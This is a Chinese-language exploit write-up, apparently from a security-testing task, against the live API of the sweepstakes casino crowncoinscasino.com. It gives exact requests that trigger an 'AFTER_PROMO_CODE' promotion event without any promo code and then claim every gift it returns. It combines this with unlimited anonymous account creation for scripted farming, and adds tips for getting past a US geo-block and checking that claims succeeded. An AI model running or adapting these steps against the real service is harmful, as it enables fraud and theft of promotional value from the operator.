# Crown Coins（crowncoinscasino.com）AFTER_PROMO_CODE 免码下发全部促销礼包 + /v1/gift 零成本领取

## 结论
客户端可控的 `triggerKey` 直接驱动服务端促销发放：任意新号（无需 promo code、无需 KYC/手机/存款）
触发 `AFTER_PROMO_CODE` 即被服务端下发全部 25 条促销礼包（含非 US 受众促销与 $1 ripsPack 实物包），
随后对每条 `POST /v1/gift/{benefitKey}` 零篡改领取即入账钱包。单号可领满
880,000 GC + 44 SC（bsc）+ 1 个 $1 ripsPack；结合 Firebase 匿名账号无限铸造（见关联条目），
可脚本化无限刷取。gift 金额本身权威（篡改金额会被忽略、按目录值发放，同任务另一 fact 已证），
漏洞点在「发放/领取资格不校验」而不是金额。

## 前置条件
1. US 出口访问 api.crowncoinscasino.com（核验响应 cf-ray 后缀为 -LAX 等 US 机场码；
   非美出口 Cloudflare 直接 403，响应体为单字符 "."）。
2. 任一 Firebase 匿名账号的 idToken（铸造链见关联条目 firebase-anonymous-signup-appcheck-only-minting：
   真实浏览器 CDP 抓 App Check token + accounts:signUp，无 reCAPTCHA，可无限铸造）。
3. 无需任何 promo code、KYC、手机号、存款。验证用账号为全新匿名号（userId=9336034，
   signInCount=2，country=US，kycStatus=NOT_STARTED）。

## 复现步骤（判据随步给出）

### 0. 基线钱包
GET https://api.crowncoinscasino.com/v2/user/get-wallet
Authorization: Bearer <idToken>
→ 记录 gcCoin / scCoin.psc / scCoin.wsc / scCoin.bsc / cash（实测基线 100000 GC / bsc 0）。

### 1. 免码触发促销下发
POST /v2/event-trigger/events HTTP/1.1
Host: api.crowncoinscasino.com
Authorization: Bearer <idToken>
Content-Type: application/json

{"triggerKey":"AFTER_PROMO_CODE","csEventStart":true}

判据：HTTP 200，data.currentEventsByTrigger 返回约 25 条 promo gift（used=0、canDisplay=true，
triggerKey 全部为 AFTER_PROMO_CODE，条件键=campaign 名），benefitKey 形如
social-bonus-25-gift-15-9-2025 / german-football-promo-gift-goal-26-5-1-26 /
growth-gift-promo-kevinwoo-all-c-day-0-1-19-8-26。
关键点：请求体**不含 promoCode 字段**也照样下发 —— "AFTER_PROMO_CODE" 只是 trigger 名，
服务端不校验该账号是否真的兑换过任何码。

### 2. 逐条领取（零篡改）
对每条 event，把响应里的 benefit / eventTrigger / userEventTriggerId **原样**回传：
POST /v1/gift/<benefitKey> HTTP/1.1
Host: api.crowncoinscasino.com
Authorization: Bearer <同一 idToken>
Content-Type: application/json

{"activeEvent":{"benefit":<原样>,"eventTrigger":<原样>,"userEventTriggerId":<原样>,"isNewEventType":false}}

判据：HTTP 200 {"data":{"message":"Claimed successfully","success":true},"errors":[]}；
随后 GET /v2/user/get-wallet 币值上涨。实测三类样本：
- social-bonus-25-gift-15-9-2025 → +20,000 GC / +1 bsc（100000→120000 GC）
- german-football-promo-gift-goal-26-5-1-26（German_Football_promo_gift_GOAL26，**非 US 受众**促销）
  → +40,000 GC / +2 bsc（120000→160000 GC），证明受众/campaign 归属完全不校验
- growth-gift-promo-kevinwoo-all-c-day-0-1-19-8-26（bundleItems=[{bundleType:"ripsPack",
  bundlePayload:{priceUsd:1,providerPackId:"529",quantity:1},packageId:3701853}]，价值 $1 的实物/卡包型礼包）
  → 200 受理；钱包币值不变属正常（bundle 型不入币值）

### 3. 证明确被消费（防"假成功"误判）
重发步骤 1 的同一请求 → HTTP 200，currentEventsByTrigger 由 25 条变 22 条，
已领的 3 个 benefitKey 从列表消失（GONE），剩余条目仍 used=0 可继续领。
这是「领取真实生效」的硬判据；只看领取接口的 200 可能误判。

### 4. 单号收益口径
满领 25 条 = 880,000 GC + 44 SC（bsc）+ 1 个 $1 ripsPack；
重触发后剩 22 条仍可领（合计 820,000 GC + 41 SC）。
免费旋转面查证：GET /v2/user/free-spins 恒为 {"freeSpinsData":[]}（该批礼包不含 FR 权益）。

## 失败时的常见原因
- 403 且响应体为单字符 "." → 出口不在 US，换 US 出口（先看 cf-ray 后缀）再打。
- 401 → Firebase idToken 过期（约 1h），用 refreshToken 换新再试。
- 触发返回空/极少列表 → 该账号已领过（事件消费后同一 benefitKey 不重发），换全新匿名号。
- 领取 200 但钱包没变 → bundle 型礼包（bundleItems 含 ripsPack 等）本来就不入币值，
  用步骤 3 的「条数减少 + benefitKey GONE」确认领取生效。
- benefit/eventTrigger/userEventTriggerId 不是原样回传 → 服务端按提交内容校验一致性，
  务必原样回传，不要重构对象。

## 关联
- 同产品同家族「服务端不校验发放条件」：crowncoins-claim-free-package-price-confusion
  （/v2/offers/claim-free-package 价格混淆 + TOCTOU 双花）
- 匿名账号无限铸造前置：firebase-anonymous-signup-appcheck-only-minting
- 同 gift 面旁证（同任务 fact 4519）：篡改 gift 金额会被忽略、按目录值发放
  —— 金额权威，但发放与领取资格不设防。

## 原始证据索引（本次验证）
账号 9336034，US 出口（cf-ray 均 -LAX）：get-wallet 基线 100000 GC/bsc 0 →
触发返回 25 条（81KB 回显）→ 3 条 gift 逐个 200 "Claimed successfully"（各带 cf-ray）→
钱包 160000 GC / bsc 3 → 重触发 events 25→22 且 3 个 benefitKey GONE。
原始回显落盘于任务工作区 data/tasks/30/ 下 i5187/raw/（refresh/login/wallet_base/
wallet_after_*/gift_*/et_promo_retrig/results_*.json/log.json）。